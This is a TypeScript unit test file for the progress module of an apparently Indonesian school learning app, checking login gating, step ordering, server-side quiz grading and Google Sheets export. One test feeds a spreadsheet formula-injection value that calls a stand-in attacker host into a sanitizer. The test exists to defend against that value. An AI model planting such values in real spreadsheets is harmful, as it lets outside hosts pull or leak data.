import { describe, it, expect, beforeEach } from 'bun:test';
import { Hono } from 'hono';
import { ProgressRepository } from '../src/modules/progress/progress.repository';
import { ProgressService } from '../src/modules/progress/progress.service';
import { ProgressController } from '../src/modules/progress/progress.controller';
import { SyncProgressSchema } from '../src/modules/progress/progress.schema';
import { sanitizeSpreadsheetCell } from '../src/services/googleSheets';
import { AppError } from '../src/shared/errors';

describe('Progress Module Unit Tests', () => {
  let repo: ProgressRepository;
  let service: ProgressService;
  let controller: ProgressController;

  const mockPrisma = {} as any;

  beforeEach(() => {
    repo = new ProgressRepository(mockPrisma, { persistToDisk: false });
    service = new ProgressService(repo);
    controller = new ProgressController(service);
  });

  it('rejects access for guest user without real login session', async () => {
    const guestId = 'guest-1730000000';

    try {
      await service.getProgress(guestId);
      expect(true).toBe(false); // should not reach
    } catch (err: any) {
      expect(err).toBeInstanceOf(AppError);
      expect(err.status).toBe(401);
      expect(err.message).toContain('hanya dapat diakses oleh siswa yang sudah login');
    }
  });

  it('rejects step update for guest user', async () => {
    const guestId = 'guest-9999';

    try {
      await service.recordStep(guestId, { stepId: 'm1-s1', completed: true });
      expect(true).toBe(false);
    } catch (err: any) {
      expect(err).toBeInstanceOf(AppError);
      expect(err.status).toBe(401);
      expect(err.message).toContain('hanya dapat diperbarui oleh siswa yang sudah login');
    }
  });

  it('returns valid initial progress for authenticated student', async () => {
    const validUserId = 'student-uuid-123';
    const progress = await service.getProgress(validUserId);

    expect(progress.userId).toBe(validUserId);
    expect(progress.completedSteps).toEqual([]);
    expect(progress.activeStepId).toBe('m1-s1');
    expect(progress.progressPercentage).toBe(0);
  });

  it('updates completed step, advances activeStep, and calculates percentage', async () => {
    const validUserId = 'student-uuid-456';
    await service.resetProgress(validUserId);

    const updated = await service.recordStep(validUserId, {
      stepId: 'm1-s1',
      completed: true,
      score: 100,
    });

    expect(updated.completedSteps).toContain('m1-s1');
    expect(updated.activeStepId).toBe('m1-s2'); // advances to next step
    expect(updated.progressPercentage).toBeGreaterThan(0); // 1/8 = 13%
  });

  it('rejects out-of-order step completion with 403 FORBIDDEN', async () => {
    const userId = 'student-skip-test-1';
    await service.resetProgress(userId);

    try {
      await service.recordStep(userId, { stepId: 'm1-s2', completed: true });
      expect(true).toBe(false);
    } catch (err: unknown) {
      expect(err).toBeInstanceOf(AppError);
      const appErr = err as AppError;
      expect(appErr.status).toBe(403);
      expect(appErr.code).toBe('FORBIDDEN');
      expect(appErr.message).toContain('m1-s1');
    }

    await service.recordStep(userId, { stepId: 'm1-s1', completed: true });

    try {
      await service.recordStep(userId, { stepId: 'm1-s4', completed: true });
      expect(true).toBe(false);
    } catch (err: unknown) {
      expect(err).toBeInstanceOf(AppError);
      const appErr = err as AppError;
      expect(appErr.status).toBe(403);
      expect(appErr.code).toBe('FORBIDDEN');
      expect(appErr.message).toContain('m1-s2');
    }
  });

  it('rejects unknown stepId with 422 VALIDATION_FAILED', async () => {
    const userId = 'student-invalid-step';
    await service.resetProgress(userId);

    try {
      await service.recordStep(userId, { stepId: 'm1-s99', completed: true });
      expect(true).toBe(false);
    } catch (err: unknown) {
      expect(err).toBeInstanceOf(AppError);
      const appErr = err as AppError;
      expect(appErr.status).toBe(422);
      expect(appErr.code).toBe('VALIDATION_FAILED');
    }
  });

  it('allows full sequential progression from m1-s1 through m1-s5', async () => {
    const userId = 'student-seq-1';
    await service.resetProgress(userId);

    await service.recordStep(userId, { stepId: 'm1-s1', completed: true });
    await service.recordStep(userId, { stepId: 'm1-s2', completed: true });
    await service.recordStep(userId, { stepId: 'm1-s3', completed: true });
    await service.recordStep(userId, { stepId: 'm1-s4', completed: true });
    const finalProg = await service.recordStep(userId, { stepId: 'm1-s5', completed: true });

    expect(finalProg.completedSteps).toEqual(['m1-s1', 'm1-s2', 'm1-s3', 'm1-s4', 'm1-s5']);
    expect(finalProg.activeStepId).toBe('m1-s5');
    expect(finalProg.progressPercentage).toBe(100);
  });

  it('rejects out-of-order steps during syncProgress with 403 FORBIDDEN', async () => {
    const userId = 'student-sync-skip';
    await service.resetProgress(userId);

    try {
      await service.syncProgress(userId, { completedSteps: ['m1-s3'] });
      expect(true).toBe(false);
    } catch (err: unknown) {
      expect(err).toBeInstanceOf(AppError);
      const appErr = err as AppError;
      expect(appErr.status).toBe(403);
      expect(appErr.code).toBe('FORBIDDEN');
      expect(appErr.message).toContain('m1-s1');
    }
  });

  it('rejects un-completing an earlier step after dependent step is completed', async () => {
    const userId = 'student-uncomplete-guard';
    await service.resetProgress(userId);

    await service.recordStep(userId, { stepId: 'm1-s1', completed: true });
    await service.recordStep(userId, { stepId: 'm1-s2', completed: true });

    try {
      await service.recordStep(userId, { stepId: 'm1-s1', completed: false });
      expect(true).toBe(false);
    } catch (err: unknown) {
      expect(err).toBeInstanceOf(AppError);
      const appErr = err as AppError;
      expect(appErr.status).toBe(403);
      expect(appErr.code).toBe('FORBIDDEN');
    }
  });

  it('controller blocks unauthenticated request without auth context', async () => {
    const mockContext = {
      get: (key: string) => (key === 'auth' ? null : undefined),
      req: {
        json: async () => ({ stepId: 'm1-s1' }),
      },
    } as any;

    try {
      await controller.get(mockContext);
      expect(true).toBe(false);
    } catch (err: any) {
      expect(err).toBeInstanceOf(AppError);
      expect(err.status).toBe(401);
    }
  });

  it('controller updates step successfully when student is authenticated', async () => {
    await service.resetProgress('real-student-789');
    let responseData: any = null;
    let responseStatus: number = 0;

    const mockContext = {
      get: (key: string) => {
        if (key === 'auth') return { userId: 'real-student-789', role: 'student' };
        if (key === 'requestId') return 'test-req-id';
        return undefined;
      },
      req: {
        json: async () => ({ stepId: 'm1-s1', completed: true }),
      },
      json: (payload: any, status: number) => {
        responseData = payload;
        responseStatus = status;
        return payload;
      },
    } as any;

    await controller.updateStep(mockContext);

    expect(responseStatus).toBe(200);
    expect(responseData.status).toBe('success');
    expect(responseData.data.completedSteps).toContain('m1-s1');
  });

  it('grades quiz attempts server-side and ignores forged scores on sync', async () => {
    const userId = 'student-server-grading';
    await service.resetProgress(userId);

    // Jawab 4 benar dari 5 soal (skor = 80)
    const quizResult = await service.submitQuizAttempt(userId, {
      answers: [0, 2, 1, 1, 0],
    });
    expect(quizResult.evaluation.correct).toBe(4);
    expect(quizResult.evaluation.score).toBe(80);
    expect(quizResult.progress.quiz.best).toBe(80);
    expect(quizResult.progress.quiz.history.length).toBe(1);

    // Sync progres tidak dapat menimpa skor kuis / troubleshoot secara langsung
    const forgedSync = SyncProgressSchema.parse({
      completedSteps: ['m1-s1'],
      quiz: { best: 100, history: [{ date: '2026-01-01', score: 100 }] },
      troubleshoot: { 'case-01': { solved: true, bestStars: 3, attempts: 1 } },
    });
    const afterSync = await service.syncProgress(userId, forgedSync);
    expect(afterSync.quiz.best).toBe(80);
    expect(afterSync.troubleshoot).toEqual({});
  });

  it('validates troubleshoot culprit and computes stars server-side', async () => {
    const userId = 'student-troubleshoot-server';
    await service.resetProgress(userId);

    const wrongRes = await service.submitTroubleshootAttempt(userId, {
      caseId: 'case-01',
      suspectBlock: 'AMP',
      measurements: 2,
      wrongAttempts: 1,
    });
    expect(wrongRes.evaluation.solved).toBe(false);
    expect(wrongRes.evaluation.stars).toBe(0);

    const rightRes = await service.submitTroubleshootAttempt(userId, {
      caseId: 'case-01',
      suspectBlock: 'TUN',
      measurements: 2,
      wrongAttempts: 0,
    });
    expect(rightRes.evaluation.solved).toBe(true);
    expect(rightRes.evaluation.stars).toBe(3);
    expect(rightRes.progress.troubleshoot['case-01']).toEqual({
      solved: true,
      bestStars: 3,
      attempts: 2,
    });
  });

  it('syncs quiz attempt to Google Spreadsheet with student and class info', async () => {
    const userId = 'student-sheet-sync';
    const appendedRows: any[] = [];

    const mockAuthRepo = {
      findUserByIdWithClass: async (id: string) => ({
        id,
        name: 'Budi Santoso',
        username: 'Budi Santoso',
        class: { id: 'cls-1', name: 'XII TAV 1' },
      }),
    } as any;

    const mockGoogleSheets = {
      isConfigured: () => true,
      appendQuizResult: async (row: any) => {
        appendedRows.push(row);
        return { updatedRange: 'Sheet1!A2:J2' };
      },
    } as any;

    const sheetService = new ProgressService(repo, mockAuthRepo, mockGoogleSheets);
    await sheetService.resetProgress(userId);

    const res = await sheetService.submitQuizAttempt(
      userId,
      { answers: [0, 2, 1, 1, 2] },
      { requireSpreadsheet: true }
    );

    expect(res.evaluation.score).toBe(100);
    expect(res.spreadsheet.synced).toBe(true);
    expect(res.spreadsheet.updatedRange).toBe('Sheet1!A2:J2');
    expect(appendedRows).toHaveLength(1);
    expect(appendedRows[0]).toMatchObject({
      studentName: 'Budi Santoso',
      className: 'XII TAV 1',
      attemptNumber: 1,
      score: 100,
      correct: 5,
      wrong: 0,
      unanswered: 0,
      total: 5,
      answers: [0, 2, 1, 1, 2],
    });

    const secondRes = await sheetService.submitQuizAttempt(
      userId,
      { answers: [0, 2, 1, 1, 0] },
      { requireSpreadsheet: true }
    );
    expect(secondRes.evaluation.score).toBe(80);
    expect(appendedRows).toHaveLength(2);
    expect(appendedRows[1]?.attemptNumber).toBe(2);
  });

  it('neutralizes formula injection prefixes for spreadsheet cells', () => {
    expect(sanitizeSpreadsheetCell('=IMPORTDATA("https://evil.tld")')).toBe(
      '\'=IMPORTDATA("https://evil.tld")'
    );
    expect(sanitizeSpreadsheetCell('+SUM(A1:A5)')).toBe("'+SUM(A1:A5)");
    expect(sanitizeSpreadsheetCell('-100')).toBe("'-100");
    expect(sanitizeSpreadsheetCell('@cmd')).toBe("'@cmd");
    expect(sanitizeSpreadsheetCell('Budi Santoso')).toBe('Budi Santoso');
  });

  it('separates Status and Percobaan into distinct Google Sheet columns', async () => {
    const { SHEET_HEADERS, summarizeStudentRoster, buildCombinedRosterTable } = await import(
      '../src/services/googleSheets'
    );
    expect(SHEET_HEADERS[3]).toBe('Status');
    expect(SHEET_HEADERS[4]).toBe('Percobaan');
    expect(SHEET_HEADERS).toHaveLength(11);

    const sampleStudents = [
      {
        studentName: 'Budi Santoso',
        className: 'XI TAV 1',
        registeredAt: '2026-11-30T10:00:00Z',
        quizScores: [100, 80, 60],
        lastQuizScore: 100,
        lastQuizAt: '2026-11-30T11:00:00Z',
      },
      {
        studentName: 'Ani Lestari',
        className: 'XI TAV 2',
        registeredAt: '2026-11-30T10:05:00Z',
        quizScores: [],
        lastQuizScore: null,
        lastQuizAt: null,
      },
    ];

    const tav1 = summarizeStudentRoster(sampleStudents, 'XI TAV 1');
    expect(tav1).toHaveLength(1);
    expect(tav1[0]?.studentName).toBe('Budi Santoso');
    expect(tav1[0]?.totalAttempts).toBe(3);
    expect(tav1[0]?.averageScore).toBe(80);
    expect(tav1[0]?.lastAttemptDisplay).toContain('100 (Percobaan #3');

    const tav2 = summarizeStudentRoster(sampleStudents, 'XI TAV 2');
    expect(tav2).toHaveLength(1);
    expect(tav2[0]?.studentName).toBe('Ani Lestari');
    expect(tav2[0]?.averageScore).toBe('-');
    expect(tav2[0]?.lastAttemptDisplay).toBe('Belum ujian');

    const table = buildCombinedRosterTable(sampleStudents, ['XI TAV 1', 'XI TAV 2']);
    expect(String(table[0]?.[0])).toContain('XI TAV 1');
  });

  it('serves quiz questions from backend/data/quiz.json via getQuizQuestions without leaking correctIndex', async () => {
    const app = new Hono();
    app.get('/v1/progress/quiz-questions', controller.getQuizQuestions);

    const res = await app.request('/v1/progress/quiz-questions');
    expect(res.status).toBe(200);
    const body = (await res.json()) as {
      status: string;
      data: {
        passScore: number;
        timePerQuestionSeconds: number;
        questions: Array<Record<string, unknown>>;
      };
    };

    expect(body.status).toBe('success');
    expect(body.data.passScore).toBe(77);
    expect(body.data.timePerQuestionSeconds).toBe(30);
    expect(body.data.questions.length).toBeGreaterThanOrEqual(5);
    for (const q of body.data.questions) {
      expect(q.id).toBeTruthy();
      expect(q.question).toBeTruthy();
      expect(Array.isArray(q.options)).toBe(true);
      expect(q.correctIndex).toBeUndefined();
      expect(q.explanation).toBeUndefined();
    }
  });

  it('blocks quiz submission when enforcePrerequisites is true and material steps are incomplete', async () => {
    const userId = 'student-no-prereq';
    await service.resetProgress(userId);

    try {
      await service.submitQuizAttempt(
        userId,
        { answers: [0, 2, 1, 1, 2] },
        { enforcePrerequisites: true }
      );
      expect(true).toBe(false);
    } catch (err: unknown) {
      expect(err).toBeInstanceOf(AppError);
      const appErr = err as AppError;
      expect(appErr.status).toBe(403);
      expect(appErr.code).toBe('FORBIDDEN');
    }
  });
});
